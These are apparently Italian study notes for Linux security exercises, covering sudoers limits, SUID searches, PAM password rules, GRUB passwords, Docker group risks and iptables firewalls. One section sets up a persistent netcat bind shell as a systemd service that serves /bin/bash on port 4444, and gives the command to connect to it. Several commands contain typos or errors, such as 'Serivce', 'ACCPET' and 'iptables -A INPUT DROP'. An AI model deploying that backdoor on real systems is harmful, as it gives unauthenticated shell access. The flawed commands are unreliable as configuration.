# Configura sudo affinche' un utente possa eseguire un solo comando specifico con esso
# es. sudo nmap

# Creare un file di configurazione dedicato nella directory /etc/sudoers.d/
#
# Trovare il path assoluto dell'eseguibile (es. command --search powertop -> /usr/bin/powertop)
#
# Crea un file dedicato sotto /etc/sudoers.d/NUOVO_FILE
#
# all'interno scrivere: 

    NOME_UTENTE ALL=(root) /usr/bin/powertop

# Per permettere solo un comando con argomenti specifici basta scrivere il comando con i suoi argomenti nel file, esempio con nginx:

    NOME_UTENTE ALL=(root) /usr/bin/systemctl restart nginx

# NOTA: Si possono anche scrivere espressioni regolari nel sudoers file

# Per eseguire il comando ma impedendo l'esecuzione con qualsiasi tipo di argomento va specificato l'argomento vuoto con la stringa vuota "":

    NOME_UTENTE ALL=(root) /usr/bin/reboot ""

------------------------------

# Cercare tutti gli eseguibili con SUID e SGID
# Trovare eseguibili che permettono di eseguirli con privilegio di un altro utente
# attraverso SUID e SGID (Set User ID e Set Group ID)
# SUID ->quando e' attivo permette di eseguire un file con i permessi di chi lo ha creato
# es. passwd ha il bit SUID attivo ed e' di proprieta' di root -> un utente normale lo puo' usare per modificare la sua password in /etc/shadow

find -type f -executable -perm -4000 -ls -xdev 2>/dev/null
    # N.B. 4000 e' per SUID e 2000 per SGID, si puo' adoperare 6000 mettendoli in or con /6000

# Spiegazione parametri individuali: 
# /: da dove in poi cercare quindi mettiamo da root
# type -f: solo file regolari (esclude cartelle, symlink e file di dispositivo)
# -executable: Inlcude solo i file che hanno il permesso di esecuzione
# -perm: permission (-4000 SUID, -2000 SGID, /6000)
# -ls: mostra i permessi completi per ogni file
# -xdev: blocca la ricerca al solo filesystem di partenza evitando partizioni o file-system virtuali
# 2>/dev/null: re-indirizziamo lo stderr a null per evitare messaggi di permesso vietato etc.

------------------------------

# Creare uno unit file di Systemd per permettere una shell aperta a tutti sulla rete (netcat in modalità listen con il processo /bin/bash) e provare a connettersi dalla propria macchina usando netcat

# ARTICOLO UTILE: https://medium.com/@zm8870672/bind-and-reverse-shells-with-netcat-and-socat-linux-windows-6e832e583830

# assicurarsi che la versione di netcat installata supporti -e
# se non la supporta installare una che lo supporti
    apt install netcat-traditional

# Creare uno unit file, questo ci permette di sopravvivere il reboot
# creare file /etc/systemd/system/NOME-SERVIZIO-SCELTO.service con contenuto:
    [Unit]
    Description=Netcat bind shell TCP 4444
    After=network.target
    
    [Serivce]
    Type=simple
    ExecStart=/usr/bin/nc -lvnp 4444 -e /bin/bash
    Restart=always
    RestartSec=2
    
    [Install]
    WantedBy=multi-user.target
    
# attivare sul server
    systemctl daemon-reload
    systemctl enable --now NOME-SERVIZIO-SCELTO

# sul client (attaccante)
    nc SERVER-IP 4444

------------------------------

# Installare e configurare un modulo PAM per richiedere caratteristiche minime alla password
#
# modulo: libpam-pwquality
#
    sudo apt update && sudo apt install libpam-pwquality
#
# verifica che il modulo sia stato registrato automaticamente nella configurazione PAM eseguendo:
    grep pwquality /etc/pam.d/common-password
# dovrebbe uscire: 'password requisite pam_pwquality.so retry=3'

# Configura i requisiti
    sudo vim /etc/security/pwquality.conf
# opzioni da aggiunger/decommentare: 
# minlen = 8
# ucredit = -1 (sta per upper-case ed il numero indica almeno 1 carattere richiesto)
# lcredit = -1 (lower-case)
# ocredit = -1 (carattere speciale)
# dcredit = -1 (numero)
# enforce_for_root (significa che anche root viene bloccato quando imposta passwd per altri utenti)

------------------------------

# Imposta una password a GRUB così da non permettere l'avvio del sistema operativo con parametri del kernel non standard
#
# Va creato uno superuser grub
#
# 1. genera hash della password
    sudo grub-mkpasswd-pbkdf2
# copia tutta la stringa che inizia con grub.pbkdf2.sha512.1000....
# definisci utente e password in GRUB 
# modifica /etc/grub.d/40_custom aggiungendo in fondo:
    set superusers="admin"
    password_pbkdf2 admin grub.pbkdf2.sha512.10000.XXXXXXXX...

# Per evitare che altri utenti leggano il file
    sudo chmod 700 /etc/grub.d/40_custom

# A questo punto qualsiasi avvio richiederebbe la password, per permettere il boot standard:
    sudo cp /etc/grub.d/10_linux /root/10_linux.bak
    sudo sed -i 's/^CLASS="--class gnu-linux --class gnu --class os"/CLASS="--class gnu-linux --class gnu --class os --unrestricted"/' /etc/grub.d/10_linux

# rigenera la configurazione con
    sudo update-grub

------------------------------

# Rendi una cartella leggibile solo da root
    chmod 400 /PERCORSO/ASSOLUTO # Cambia i diritti in sola lettura da parte di owner (base ottale 010 000 000)
    chown root:root /PERCORSO/ASSOLUTO # Cambia l'ownership del file a root user:group

------------------------------

# Configura un utente per poter fare cat dei logs ma non essere amministratore (va configurato sudoers in modo opportuno)
#
# Creo l'utente logreader
    useradd -m logreader
    passwd logreader

# Controlla che l'utente creato non sia finito in wheel
    id logreader # OUTPUT desiderato: "no such user"

# Creo la regola sudoers
    visudo -f /etc/sudoers.d/logreader

# all'interno del file scrivo
    logreader ALL(root) /usr/bin/cat /var/log/*

# Noto che cosi' pero' e' vulnerabile ad argument injection quindi posso usare il wrapping con alias oppure una whitelist di caratteri permessi tramite espressioni regolari (regex) all'interno del file sudoers

# Aliasing:
    Cmnd_Alias LOGS = /usr/bin/cat /var/log/

    logreader ALL=(root) LOGS

#   Whitelist con regex
    logreader ALL=(root) /usr/bin/cat ^/PERCORSO/ASSOLUTO/LOG/[a-zA-Z0-9_-][a-zA-Z0-9._-]*$ # assicurarsi che cat sia scrivibile solo da root per evitare che qualcuno lo sostituisca con codice arbitrario

# esempio di regex per file log con timestamp precedente:
    logreader ALL=(root) /usr/bin/cat ^/PERCORS/ASSOLUTO/LOG/[0-9]+-[a-zA-Z0-9_-]+[.]log$
    # + indica una ripetizione di una o piu volte la regex precedente; * indica una ripetizione di zero o piu volte    

------------------------------

# Cerca tutti i processi che hanno un file descriptor (FD) aperto dentro una cartella

    lsof +D /PERCORSO/ASSOLUTO # +D fa una ricerca ricorsiva anche per le sottocartelle
    # -t puo' essere usato come argomento per riportare solo i PID dei processi senza duplicati (utile quando si vuole passare il PID come argomento ad un altro programma)
    # es. ps -fp $(lsof -f +D /PERCORSO/)

------------------------------

# Privelge escalation tramite docker
#
# Poiche il daemon docker gira come root chiunque ha accesso al socket di docker e' di fatto root sull'host

# Controllare chi appartiene al gruppo docker:
    getent group docker # Verificare che non ci siano utenti non previsti

# Aggiunger un utente al gruppo docker:
    usermod -aG docker NOME_UTENTE
    # il cambiamento non e' attivo nelle sessioni aperte (logout/login o newgrp docker)

# Verificare che il socket docker non sia esposto /var/run/docker.sock
    ls -l /var/run/docker.sock # mi aspetto: srw-rw----. 1 root docker

------------------------------

# Verificare non ci sia un file all'interno della home di un utente ma scrivibile da tutti
    find /home/NOME_UTENTE -type f -perm -o+w # permesos di scrittura valido per others

------------------------------

# Verificare non ci sia una ***cartella*** di un utente scrivibile da tutti
    find /home/NOME_UTENTE -type d -perm -o+w # permesos di scrittura valido per others

------------------------------

# Creare un utente con la password che scade ogni giorno
    useradd -m NOME_UTENTE
    passwd NOME_UTENTE
    chage -M 1 NOME_UTENTE # ATTENZIONE chage non cha**n**ge

# In un solo comando invece
    useradd -m -f 0 NOME_UTENTE

# Per farla cambiare al primo login (es. si da un account a qualcuno su una macchina e si vuole garantire che la persona cambi la password di default) dopo la prima volta non scadra' piu'
    chage -d 0 NOME_UTENTE

------------------------------

# Imposta Iptables affinche' sia permesso l'accesso alla macchina solo attraverso ssh
    # traffico di loopback permesso:
    iptables -A INPUT -i lo -j ACCEPT
    # ATTENZIONE!! vedere se richiesto dall'esercizio connessioni già stabilite e correlate
    iptables -A INPUT -m conntrack --ctstate ESTABLISHED,RELATED -j ACCEPT
    # permetti ssh in ingresso
    iptables -A INPUT -p tcp --dport 22 -m conntrack --ctstate NEW -j ACCEPT
    # blocca tutto il resto per ingresso
    iptables -P INPUT DROP

------------------------------

# Imposta Iptables affinche sia permesso l'accesso alla macchine solo vai SSH (TCP port 22) dall'IP 1.2.3.4 e ad un webserver da qualunque IP (TCP port 80 e 443)
    # loopback enabled:
    iptables -A INPUT -i lo -j ACCEPT
    # ATTENZIONE!! vedere se richiesto dall'esercizio connessioni già stabilite e correlate
    iptables -A INPUT -m conntrack --ctstate ESTABLISHED,RELATED -j ACCEPT
    # SSH solo dall'IP specificato:
    iptables -A INPUT -p tcp -s 1.2.3.4 --dport 22 -m conntrack --ctstate NEW -j ACCEPT
    # Webserver (HTTP e HTTPS) da qualunque Iptables
    iptables -A INPUT -p tcp -m multiport --dports 80,443 -m conntrack --ctstate NEW -j ACCPET
    # blocca tutto il resto
    iptable -P INPUT DROP

------------------------------

# Imposta iptables per bloccare il traffico internet sulla macchina (gli utenti non possono navigare) ma sia funzionante il webserver (TCP port 80 e 443)

# Ingesso al webserver:
    iptables -A INPUT -i lo -j ACCEPT
    # ATTENZIONE!!: Connessioni gia' stabilite (vedi se esercizio lo richiede veramente)
    iptables -A INPUT -m conntrack --ctstate ESTABLISHED,RELATED -j ACCEPT
    iptables -A INPUT -p tcp -m multiport --dports 80,443 -m conntrack --ctstate NEW -j ACCEPT
    iptables -P INPUT DROP

# Traffico in uscita
    iptables -A OUTPUT -o lo -j ACCEPT
    # ATTENZIONE!!: Connessioni gia' stabilite (vedi se esercizio lo richiede veramente)
    iptables -A OUTPUT -m conntrack --ctstate ESTABLISHED,RELATED -j ACCEPT
    iptables -P OUTPUT DROP

------------------------------

# Imposta Iptables affinchè sia permesso l'accesso alla macchina solo via SSH (TCP port 22) e ad un webserver (TCP port 80 e 443)

    iptables -A INPUT -i lo -j ACCEPT
    
    # ATTENZIONE!!: Connessioni gia' stabilite (vedi se esercizio lo richiede veramente)
    iptables -A INPUT -m conntrack --ctstate ESTABLISHED,RELATED -j ACCEPT

    iptables -A INPUT -p tcp -m multiport --dports 22,80,443 -m conntrack --ctstate NEW -j ACCEPT
    iptables -A INPUT DROP


































    




























